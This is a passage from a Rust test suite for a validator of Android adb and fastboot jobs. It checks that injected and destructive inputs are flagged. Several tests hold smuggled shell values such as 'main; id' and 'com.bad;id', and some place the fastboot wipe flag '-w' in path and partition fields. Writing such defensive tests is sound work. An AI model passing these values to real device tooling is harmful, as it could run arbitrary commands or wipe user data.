        // Logcat clear_first emits DESTRUCTIVE_OP warning
        let mut lc = AndroidJob {
            tool: ToolFamily::Adb,
            operation: AndroidOperation::Logcat,
            ..Default::default()
        };
        lc.logcat_opts.clear_first = true;
        lc.logcat_opts.filter_specs = vec!["ActivityManager:I".to_string(), "*:S".to_string()];
        let lc_findings = validate_job(&lc);
        assert!(lc_findings.iter().any(|f| f.code == "DESTRUCTIVE_OP"));
        assert!(!lc_findings.iter().any(|f| f.severity == ValidationSeverity::Error));

        // Logcat unsafe buffer, format, filter_spec flag injection, and extra_args
        let mut bad_lc = AndroidJob {
            tool: ToolFamily::Adb,
            operation: AndroidOperation::Logcat,
            extra_args: vec!["-f".to_string(), "/sdcard/out.log".to_string()],
            ..Default::default()
        };
        bad_lc.logcat_opts.buffers = vec!["main; id".to_string()];
        bad_lc.logcat_opts.format = "threadtime && id".to_string();
        bad_lc.logcat_opts.filter_specs = vec!["-c".to_string(), "Tag:Z".to_string()];
        let bad_lc_findings = validate_job(&bad_lc);
        assert!(bad_lc_findings.iter().any(|f| f.code == "INVALID_LOGCAT_OPTION"));
        assert!(bad_lc_findings.iter().any(|f| f.code == "INVALID_LOGCAT_FILTER"));
        assert!(bad_lc_findings.iter().any(|f| f.code == "UNSAFE_SHELL_EXTRA_ARGS"));

        // BackupAb unsafe output path, package injection, and extra_args
        let mut bad_bak = AndroidJob {
            tool: ToolFamily::Adb,
            operation: AndroidOperation::BackupAb,
            target_path: "-shared".to_string(),
            extra_args: vec!["-system".to_string()],
            ..Default::default()
        };
        bad_bak.backup_opts.packages = vec!["com.good.app".to_string(), "com.bad;id".to_string()];
        let bad_bak_findings = validate_job(&bad_bak);
        assert!(bad_bak_findings.iter().any(|f| f.code == "INVALID_BACKUP_OUTPUT"));
        assert!(bad_bak_findings.iter().any(|f| f.code == "INVALID_PACKAGE_ID"));
        assert!(bad_bak_findings.iter().any(|f| f.code == "UNSAFE_SHELL_EXTRA_ARGS"));

        // Valid BackupAb passes with 0 errors
        let mut ok_bak = AndroidJob {
            tool: ToolFamily::Adb,
            operation: AndroidOperation::BackupAb,
            target_path: "backup.ab".to_string(),
            ..Default::default()
        };
        ok_bak.backup_opts.all_apps = false;
        ok_bak.backup_opts.packages = vec!["com.example.demo".to_string()];
        assert!(
            !validate_job(&ok_bak)
                .iter()
                .any(|f| f.severity == ValidationSeverity::Error)
        );
    }

    #[test]
    fn enforces_extra_args_and_cli_flag_injection_guards_across_operations() {
        // FastbootBoot with -w in extra_args must be rejected as an Error and flagged destructive
        let fb_boot = AndroidJob {
            tool: ToolFamily::Fastboot,
            operation: AndroidOperation::FastbootBoot,
            source_path: "boot.img".to_string(),
            extra_args: vec!["-w".to_string()],
            ..Default::default()
        };
        assert!(fb_boot.is_destructive());
        assert!(
            validate_job(&fb_boot)
                .iter()
                .any(|f| f.code == "DISALLOWED_EXTRA_ARGS" && f.severity == ValidationSeverity::Error)
        );

        // InspectArtifact permits parser-emitted --format / --timeline pairs, rejects arbitrary flags
        let ok_inspect = AndroidJob {
            tool: ToolFamily::Forensics,
            operation: AndroidOperation::InspectArtifact,
            source_path: "app.apk".to_string(),
            extra_args: vec!["--format".to_string(), "json".to_string()],
            ..Default::default()
        };
        assert!(
            !validate_job(&ok_inspect)
                .iter()
                .any(|f| f.severity == ValidationSeverity::Error)
        );

        let bad_inspect = AndroidJob {
            tool: ToolFamily::Forensics,
            operation: AndroidOperation::InspectArtifact,
            source_path: "app.apk".to_string(),
            extra_args: vec!["--unknown".to_string(), "val".to_string()],
            ..Default::default()
        };
        assert!(
            validate_job(&bad_inspect)
                .iter()
                .any(|f| f.code == "DISALLOWED_EXTRA_ARGS" && f.severity == ValidationSeverity::Error)
        );

        // Shell rejects control characters in extra_args
        let bad_shell = AndroidJob {
            tool: ToolFamily::Adb,
            operation: AndroidOperation::Shell,
            target_path: "getprop".to_string(),
            extra_args: vec!["ok\nid".to_string()],
            ..Default::default()
        };
        assert!(
            validate_job(&bad_shell)
                .iter()
                .any(|f| f.code == "UNSAFE_SHELL_EXTRA_ARGS" && f.severity == ValidationSeverity::Error)
        );

        // Serial, compression, slot, partition, getvar, and path flag injection are all Error
        let mut bad_pull = AndroidJob {
            tool: ToolFamily::Adb,
            operation: AndroidOperation::Pull,
            serial: "-e".to_string(),
            source_path: "-a".to_string(),
            target_path: "-z".to_string(),
            ..Default::default()
        };
        bad_pull.transfer_opts.compression = Some("evil".to_string());
        let pull_findings = validate_job(&bad_pull);
        assert!(
            pull_findings
                .iter()
                .any(|f| f.code == "INVALID_SERIAL" && f.severity == ValidationSeverity::Error)
        );
        assert!(
            pull_findings
                .iter()
                .any(|f| f.code == "INVALID_COMPRESSION" && f.severity == ValidationSeverity::Error)
        );
        assert!(
            pull_findings
                .iter()
                .any(|f| f.code == "UNSAFE_PATH_ARG" && f.severity == ValidationSeverity::Error)
        );

        let mut bad_fb = AndroidJob {
            tool: ToolFamily::Fastboot,
            operation: AndroidOperation::FastbootFlash,
            source_path: "-w".to_string(),
            ..Default::default()
        };
        bad_fb.fastboot_opts.partition = "-w".to_string();
        bad_fb.fastboot_opts.slot = Some("c".to_string());
        let fb_findings = validate_job(&bad_fb);
        assert!(
            fb_findings
                .iter()
                .any(|f| f.code == "INVALID_PARTITION" && f.severity == ValidationSeverity::Error)
        );
        assert!(
            fb_findings
                .iter()
                .any(|f| f.code == "INVALID_FASTBOOT_SLOT" && f.severity == ValidationSeverity::Error)
        );
        assert!(
            fb_findings
                .iter()
                .any(|f| f.code == "UNSAFE_PATH_ARG" && f.severity == ValidationSeverity::Error)
        );

        let bad_getvar = AndroidJob {
            tool: ToolFamily::Fastboot,
            operation: AndroidOperation::FastbootGetvar,
            target_path: "-w".to_string(),
            ..Default::default()
        };
        assert!(
            validate_job(&bad_getvar)
                .iter()
                .any(|f| f.code == "INVALID_FASTBOOT_VAR" && f.severity == ValidationSeverity::Error)
        );
    }
}
